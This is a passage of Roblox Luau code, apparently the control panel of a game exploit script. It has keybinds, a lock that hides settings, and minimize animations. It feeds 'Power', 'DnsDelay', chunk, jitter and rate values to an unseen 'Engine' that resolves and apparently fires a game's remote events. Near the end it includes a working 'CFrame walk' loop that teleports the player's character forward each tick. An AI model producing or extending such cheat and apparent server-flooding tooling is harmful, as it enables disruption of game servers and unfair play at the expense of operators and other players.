			if savedBoxTexts[box] ~= nil then
				box.Text = savedBoxTexts[box]
				savedBoxTexts[box] = nil
			end
		end
	end
	for _, btn in ipairs(secretKeyLabels) do
		if on then
			if savedKeyTexts[btn] == nil then savedKeyTexts[btn] = btn.Text end
			btn.Text = ""
		else
			if savedKeyTexts[btn] ~= nil then
				btn.Text = savedKeyTexts[btn]
				savedKeyTexts[btn] = nil
			end
		end
	end
end

local function refreshKey()
	if cfg.uiLocked then
		keyBtn.Text = ""
		padBtn.Text = ""
	else
		keyBtn.Text = prettyKey(cfg.Key)
		padBtn.Text = prettyKey(cfg.ControllerBind)
	end
end

local function cancelListening()
	if not listening and not listeningPad then return end
	listening = false
	listeningPad = false
	listenToken += 1
	refreshKey()
	keyBtn.TextColor3 = C.White
	padBtn.TextColor3 = C.White
	keyBtn.TextTransparency = 0
	padBtn.TextTransparency = 0
end

local function beginListen(pad)
	if listening or listeningPad then return end
	listenToken += 1
	local token = listenToken
	if pad then
		listeningPad = true
		padBtn.Text = "..."
		padBtn.TextColor3 = C.White
	else
		listening = true
		keyBtn.Text = "..."
		keyBtn.TextColor3 = C.White
	end
	playSfx("Keybind")
	task.spawn(function()
		while listenToken == token and (listening or listeningPad) do
			local b = pad and padBtn or keyBtn
			tween(b, 0.45, { TextTransparency = 0.55 })
			task.wait(0.45)
			if listenToken ~= token or not (listening or listeningPad) then break end
			tween(b, 0.45, { TextTransparency = 0 })
			task.wait(0.45)
		end
	end)
	task.delay(2, function()
		if token ~= listenToken then return end
		cancelListening()
	end)
end

UserInputService.InputBegan:Connect(function(input)
	if not (listening or listeningPad) then return end
	if input.UserInputType ~= Enum.UserInputType.MouseButton1
		and input.UserInputType ~= Enum.UserInputType.Touch then return end
	local objs = playerGui:GetGuiObjectsAtPosition(input.Position.X, input.Position.Y)
	for _, obj in ipairs(objs) do
		if obj == keyBtn or obj == padBtn then return end
	end
	cancelListening()
end)

-- ── Live sync to engine ──
local function applyPowerToEngine()
	Engine.setPower(math.clamp(math.floor(cfg.Power), POWER_MIN, POWER_MAX))
end
local function applyDelayToEngine()
	Engine.setDelay(math.clamp(cfg.DnsDelay, DELAY_MIN, DELAY_MAX))
end
local function applyEngineConfig()
	Engine.setKid(cfg.KidIndex)
	Engine.setChunk(cfg.Chunk)
	Engine.setJitter(cfg.Jitter)
	Engine.setRate(cfg.MaxRate)
end

local function setPower(v, silent)
	v = tonumber(v)
	if not v then v = cfg.Power end
	if v > 0 and v < 1000 then v = v * 1000000 end
	cfg.Power = math.clamp(math.floor(v), POWER_MIN, POWER_MAX)
	if cfg.uiLocked then
		powerBox.Text = ""
	else
		powerBox.Text = fmtPower(cfg.Power)
		flash(powerBox)
	end
	savedBoxTexts[powerBox] = nil
	applyPowerToEngine()
	if not silent then playSfx("Click") end
	save()
end

local function setDnsDelay(v, silent)
	v = tonumber(v) or cfg.DnsDelay
	cfg.DnsDelay = math.clamp(v, DELAY_MIN, DELAY_MAX)
	if cfg.uiLocked then
		delayBox.Text = ""
	else
		delayBox.Text = fmtDelay(cfg.DnsDelay)
		flash(delayBox)
	end
	savedBoxTexts[delayBox] = nil
	applyDelayToEngine()
	if not silent then playSfx("Click") end
	save()
end

local function setWalkDelay(v, silent)
	v = tonumber(v) or cfg.WalkDelay
	cfg.WalkDelay = math.clamp(v, 0.01, 10)
	if cfg.uiLocked then
		walkDelayBox.Text = ""
	else
		walkDelayBox.Text = string.format("%.1f", cfg.WalkDelay)
		flash(walkDelayBox)
	end
	savedBoxTexts[walkDelayBox] = nil
	if not silent then playSfx("Click") end
	save()
end

local function setStuds(v, silent)
	v = tonumber(v) or cfg.Studs
	cfg.Studs = math.clamp(math.floor(v + 0.5), 1, 100)
	if cfg.uiLocked then
		studsBox.Text = ""
	else
		studsBox.Text = tostring(cfg.Studs)
		flash(studsBox)
	end
	savedBoxTexts[studsBox] = nil
	if not silent then playSfx("Click") end
	save()
end

local function setUIActive(on)
	if on then
		startBtn.Text = "STOP"
		startBtn:SetAttribute("hoverBase", C.Card2)
		tween(startBtn, 0.25, { BackgroundColor3 = C.Card2 })
		tween(startBtn, 0.25, { TextColor3 = C.Text })
		startStroke.Color = C.Line
		miniStart.Text = "STOP"
		miniStart:SetAttribute("hoverBase", C.Card2)
		tween(miniStart, 0.25, { BackgroundColor3 = C.Card2 })
		tween(miniStart, 0.25, { TextColor3 = C.Text })
		miniStartStroke.Color = C.Line
	else
		startBtn.Text = "START"
		startBtn:SetAttribute("hoverBase", C.White)
		tween(startBtn, 0.25, { BackgroundColor3 = C.White })
		tween(startBtn, 0.25, { TextColor3 = C.Black })
		startStroke.Color = C.White
		miniStart.Text = "ACTIVATE"
		miniStart:SetAttribute("hoverBase", C.White)
		tween(miniStart, 0.25, { BackgroundColor3 = C.White })
		tween(miniStart, 0.25, { TextColor3 = C.Black })
		miniStartStroke.Color = C.White
	end
	startGrad.Enabled = not on
	miniGrad.Enabled = not on
end

local function setActive(v, quiet)
	v = v and true or false
	if v == active then return end
	active = v
	setUIActive(v)
	mainScale.Scale = 0.99
	tween(mainScale, 0.3, { Scale = 1 }, Enum.EasingStyle.Back)
	if v then
		applyEngineConfig()
		applyPowerToEngine()
		applyDelayToEngine()
		Engine.start()
	else
		Engine.stop()
	end
	if not quiet then playSfx(v and "Start" or "Stop") end
end

local function setLocked(v)
	cfg.uiLocked = v and true or false
	if v then
		lockBtn.BackgroundColor3 = C.White
		lockBtn.TextColor3 = C.Black
		lockBtn:SetAttribute("hoverBase", C.White)
	else
		lockBtn.BackgroundColor3 = C.Card2
		lockBtn.TextColor3 = C.White
		lockBtn:SetAttribute("hoverBase", C.Card2)
	end
	applySecretVisibility()
	save()
end

local function setWalkActive(on)
	if on then
		walkBtn:SetAttribute("hoverBase", C.White)
		tween(walkBtn, 0.2, { BackgroundColor3 = C.White })
		tween(walkBtn, 0.2, { TextColor3 = C.Black })
	else
		walkBtn:SetAttribute("hoverBase", C.Card2)
		tween(walkBtn, 0.2, { BackgroundColor3 = C.Card2 })
		tween(walkBtn, 0.2, { TextColor3 = C.Text })
	end
end

local function minimize()
	if not main.Visible then return end
	local pos = main.AbsolutePosition
	mini.Position = UDim2.fromOffset(pos.X, pos.Y)
	cfg.miniX, cfg.miniY = pos.X, pos.Y
	save()
	playSfx("Click")
	fadeAlpha(main, 0.15, 1)
	tween(mainScale, 0.15, { Scale = 0.92 })
	task.delay(0.16, function()
		main.Visible = false
		mainScale.Scale = 1
		setAlpha(main, 0)
		miniScale.Scale = 0.9
		setAlpha(mini, 1)
		mini.Visible = true
		fadeAlpha(mini, 0.22, 0)
		tween(miniScale, 0.26, { Scale = 1 }, Enum.EasingStyle.Back)
	end)
end

local function restore()
	if main.Visible then return end
	local pos = mini.AbsolutePosition
	playSfx("Click")
	fadeAlpha(mini, 0.15, 1)
	tween(miniScale, 0.15, { Scale = 0.92 })
	task.delay(0.16, function()
		mini.Visible = false
		miniScale.Scale = 1
		setAlpha(mini, 0)
		mini.Position = UDim2.fromOffset(pos.X, pos.Y)
		main.Position = UDim2.fromOffset(pos.X, pos.Y)
		cfg.mainX = pos.X
		cfg.mainY = pos.Y
		save()
		mainScale.Scale = 0.94
		setAlpha(main, 1)
		main.Visible = true
		fadeAlpha(main, 0.22, 0)
		tween(mainScale, 0.26, { Scale = 1 }, Enum.EasingStyle.Back)
	end)
end

bindTap(startBtn, function() playSfx("Click") setActive(not active) end)
bindTap(miniStart, function() playSfx("Click") setActive(not active) end)

local POWER_STEP_MB = 0.01
local DELAY_STEP    = 0.01

bindTap(powerMinus, function()
	local curMB = cfg.Power / 1000000
	local nextMB = math.max(POWER_MIN / 1000000, curMB - POWER_STEP_MB)
	setPower(math.floor(nextMB * 1000000 + 0.5))
end)
bindTap(powerPlus, function()
	local curMB = cfg.Power / 1000000
	local nextMB = math.min(POWER_MAX / 1000000, curMB + POWER_STEP_MB)
	setPower(math.floor(nextMB * 1000000 + 0.5))
end)
powerBox.FocusLost:Connect(function()
	if cfg.uiLocked then powerBox.Text = "" return end
	local n = parsePowerDisplay(powerBox.Text)
	if n then setPower(n) else powerBox.Text = fmtPower(cfg.Power) end
end)

bindTap(delayMinus, function()
	local nextV = math.max(DELAY_MIN, cfg.DnsDelay - DELAY_STEP)
	setDnsDelay(math.floor(nextV * 1000 + 0.5) / 1000)
end)
bindTap(delayPlus, function()
	local nextV = math.min(DELAY_MAX, cfg.DnsDelay + DELAY_STEP)
	setDnsDelay(math.floor(nextV * 1000 + 0.5) / 1000)
end)
delayBox.FocusLost:Connect(function()
	if cfg.uiLocked then delayBox.Text = "" return end
	local n = tonumber((delayBox.Text:gsub("[^%d%.]", "")))
	if n then setDnsDelay(n) else delayBox.Text = fmtDelay(cfg.DnsDelay) end
end)

bindTap(keyBtn, function() cancelListening() beginListen(false) end)
bindTap(padBtn, function() cancelListening() beginListen(true) end)

bindTap(lockBtn, function() setLocked(not cfg.uiLocked) playSfx("Click") end)
bindTap(minBtn, function() minimize() end)
bindTap(miniRestore, function() restore() end)

bindTap(walkBtn, function()
	playSfx("Click")
	Engine.cframeWalk = not Engine.cframeWalk
	setWalkActive(Engine.cframeWalk)
end)

studsBox.FocusLost:Connect(function()
	if cfg.uiLocked then studsBox.Text = "" return end
	local n = tonumber((studsBox.Text:gsub("[^%d%.]", "")))
	if n then setStuds(n) else studsBox.Text = tostring(cfg.Studs) end
end)
walkDelayBox.FocusLost:Connect(function()
	if cfg.uiLocked then walkDelayBox.Text = "" return end
	local n = tonumber(walkDelayBox.Text)
	if n then setWalkDelay(n) else walkDelayBox.Text = string.format("%.1f", cfg.WalkDelay) end
end)

hover(lockBtn, C.Card2)
hover(minBtn, C.Card2)
hover(miniRestore, C.Card2)
hover(powerMinus, C.Inner)
hover(powerPlus, C.Inner)
hover(delayMinus, C.Inner)
hover(delayPlus, C.Inner)
hover(keyBtn, C.Inner)
hover(padBtn, C.Inner)
hover(walkBtn, C.Card2)
hover(startBtn, C.White)
hover(miniStart, C.White)

-- ── Input capture ──
local function isGamepadInput(input)
	local t = input.UserInputType
	return t == Enum.UserInputType.Gamepad1 or t == Enum.UserInputType.Gamepad2
		or t == Enum.UserInputType.Gamepad3 or t == Enum.UserInputType.Gamepad4
end
local function isKeyboardInput(input) return input.UserInputType == Enum.UserInputType.Keyboard end
local function isControllerKeyCode(kc)
	if not kc then return false end
	local n = kc.Name
	return n:match("^Button") ~= nil or n:match("^DPad") ~= nil or n:match("^Thumbstick") ~= nil
end

UserInputService.InputBegan:Connect(function(input, processed)
	if listeningPad then
		if not isGamepadInput(input) then return end
		if not input.KeyCode or input.KeyCode == Enum.KeyCode.Unknown then return end
		if input.KeyCode == Enum.KeyCode.ButtonB then cancelListening() return end
		cfg.ControllerBind = input.KeyCode.Name
		listeningPad = false
		listenToken += 1
		save()
		playSfx("Keybind")
		padBtn.TextColor3 = C.White
		padBtn.TextTransparency = 0
		padBtn.Text = cfg.uiLocked and "" or prettyKey(cfg.ControllerBind)
		return
	end

	if listening then
		if not isKeyboardInput(input) then return end
		if not input.KeyCode or input.KeyCode == Enum.KeyCode.Unknown then return end
		if isControllerKeyCode(input.KeyCode) then return end
		if input.KeyCode == Enum.KeyCode.Escape then cancelListening() return end
		cfg.Key = input.KeyCode.Name
		listening = false
		listenToken += 1
		save()
		playSfx("Keybind")
		keyBtn.TextColor3 = C.White
		keyBtn.TextTransparency = 0
		keyBtn.Text = cfg.uiLocked and "" or prettyKey(cfg.Key)
		return
	end

	if not input.KeyCode or input.KeyCode == Enum.KeyCode.Unknown then return end
	if processed then return end
	if UserInputService:GetFocusedTextBox() then return end

	if input.KeyCode == Enum.KeyCode.LeftControl then
		if main.Visible then minimize() else restore() end
		return
	end
	if input.KeyCode.Name == cfg.Key then
		playSfx("Toggle")
		setActive(not active)
	end
	if input.KeyCode.Name == cfg.ControllerBind then
		playSfx("Toggle")
		setActive(not active)
	end
end)

-- ============================================================
-- CFrame walk loop
-- ============================================================
local function charParts()
	local ch = LocalPlayer and LocalPlayer.Character
	if not ch then return nil, nil end
	local root = ch:FindFirstChild("HumanoidRootPart")
		or ch:FindFirstChild("UpperTorso") or ch:FindFirstChild("Torso")
	return ch:FindFirstChildOfClass("Humanoid"), root
end

task.spawn(function()
	while gui and gui.Parent do
		if not Engine.cframeWalk then task.wait(0.1) continue end
		if not Engine.running then task.wait(0.1) continue end
		local hum, root = charParts()
		if hum and root then
			local md = hum.MoveDirection
			if md.Magnitude > 0.1 then
				local studs = (cfg.Studs and cfg.Studs > 0) and cfg.Studs or 8
				pcall(function()
					root.CFrame = root.CFrame + md.Unit * studs
				end)
			end
		end
		task.wait(cfg.WalkDelay or 0.1)
	end
end)

-- ── status dot / error feedback ──
task.spawn(function()
	while gui and gui.Parent do
		local err = active and Engine.lastError ~= nil and Engine.lastError ~= ""
		if active then
			local scol = err and C.Err or C.Line
			startStroke.Color = scol
			miniStartStroke.Color = scol
			local dcol = err and C.Err or C.White
			statusDot.BackgroundColor3 = dcol
			miniDot.BackgroundColor3 = dcol
			tween(statusDot, 0.55, { BackgroundTransparency = 0.55 })
			tween(miniDot, 0.55, { BackgroundTransparency = 0.55 })
			task.wait(0.55)
			tween(statusDot, 0.55, { BackgroundTransparency = 0 })
			tween(miniDot, 0.55, { BackgroundTransparency = 0 })
			task.wait(0.55)
		else
			startStroke.Color = C.White
			miniStartStroke.Color = C.White
			statusDot.BackgroundColor3 = C.Dim
			miniDot.BackgroundColor3 = C.Dim
			statusDot.BackgroundTransparency = 0.25
			miniDot.BackgroundTransparency = 0.25
			task.wait(0.4)
		end
	end
end)

-- ── shimmer sweep on START buttons ──
local function startShimmer(grad)
	task.spawn(function()
		while grad and grad.Parent do
			if grad.Enabled then
				grad.Offset = Vector2.new(-1.2, 0)
				local tw = tween(grad, 1.5, { Offset = Vector2.new(1.2, 0) }, Enum.EasingStyle.Sine, Enum.EasingDirection.InOut)
				if tw then
					tw.Completed:Wait()
				else
					task.wait(1.5)
				end
			else
				task.wait(0.5)
			end
		end
	end)
end
startShimmer(startGrad)
startShimmer(miniGrad)

RunService.Heartbeat:Connect(function()
	if not Engine.running then return end
	if not Engine.remote then
		tryResolveAsync()
	end
end)

-- ============================================================
-- boot
-- ============================================================
setUIActive(false)
applyEngineConfig()
applyPowerToEngine()
applyDelayToEngine()
setLocked(cfg.uiLocked)
setWalkActive(Engine.cframeWalk)
main.Visible = true
mini.Visible = false

-- entrance: window pop-in + staggered cards
do
	mainScale.Scale = 0.92
	fadeAlpha(main, 0.28, 0)
	tween(mainScale, 0.45, { Scale = 1 }, Enum.EasingStyle.Back)
	local order = { powerCard, delayCard, keyCard, startWrap, walkCard }
	for i, obj in ipairs(order) do
		local fp = obj.Position
		obj.Position = UDim2.new(fp.X.Scale, fp.X.Offset, fp.Y.Scale, fp.Y.Offset + 16)
		setAlpha(obj, 1)
		task.delay(0.05 + i * 0.055, function()
			tween(obj, 0.34, { Position = fp })
			fadeAlpha(obj, 0.3, 0)
		end)
	end
end